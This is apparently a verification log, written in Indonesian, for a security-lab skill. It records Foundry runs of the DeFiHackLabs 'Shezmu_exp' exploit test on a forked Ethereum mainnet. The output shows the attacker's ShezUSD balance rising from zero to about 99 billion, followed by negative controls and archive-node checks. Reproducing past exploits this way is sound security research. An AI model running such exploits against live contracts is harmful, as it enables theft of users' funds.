# Verifikasi

Semua keluaran di bawah adalah tempelan asli dari eksekusi di `~/.hermes/labs/defihacklabs` pada
2026-12-19, fork mainnet blok 20.794.864.

## 1. Perintah brief (MAINNET_RPC_URL)

```
$ MAINNET_RPC_URL=https://eth.drpc.org forge test --contracts ./src/test/2024-09/Shezmu_exp.sol -vv
[PASS] testExploit() (gas: 696213)
  Attacker Before exploit ShezUSD Balance: 0.000000000000000000
  Attacker After exploit ShezUSD Balance: 98999168398.020000000000000000
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 5.58s (4.84s CPU time)
```

## 2. Perintah yang disarankan skill (`--fork-url`, dijalankan dua kali)

```
$ forge test --contracts ./src/test/2024-09/Shezmu_exp.sol --fork-url https://eth.drpc.org -vv
[PASS] testExploit() (gas: 696213)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 504.43ms (825.73µs CPU time)
$ forge test --contracts ./src/test/2024-09/Shezmu_exp.sol --fork-url https://eth.drpc.org -vv
[PASS] testExploit() (gas: 696213)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 491.20ms (585.59µs CPU time)
```

Gas dan profit identik di dua jalan (deterministik).

## 3. Kontrol negatif — blok pra-deploy 20.600.000

```
$ forge test --contracts ./src/test/2024-09/Shezmu_neg_tmp.sol --fork-url https://eth.drpc.org -vv
[FAIL: Contract 0x641249dB01d5C9a04d1A223765fFd15f95167924 does not exist on active fork with id `1`]
Suite result: FAILED. 0 passed; 1 failed; 0 skipped; finished in 1.95s (553.86ms CPU time)
```

## 4. Kontrol RPC — endpoint mati harus gagal, bukan lolos senyap

```
$ forge test --contracts ./src/test/2024-09/Shezmu_exp.sol --fork-url http://127.0.0.1:1 -vv
Error: failed to retrieve chain ID from fork endpoint
- MPP HTTP request to http://127.0.0.1:1/ failed: ... Connection refused (os error 111)
```

## 5. Bukti arsip

```
$ cast code 0x641249dB01d5C9a04d1A223765fFd15f95167924 --block 20794864 --rpc-url https://eth.drpc.org | head -c 12
0x6080604052
$ cast code 0x641249dB01d5C9a04d1A223765fFd15f95167924 --block 20600000 --rpc-url https://eth.drpc.org | head -c 12
0x
```

## 6. Gate

- `yaml_check.py --laporan` → skill tidak muncul di daftar gagal.
- `skill_lint.py --laporan` → tanpa masalah untuk skill ini, tanpa benturan deskripsi.
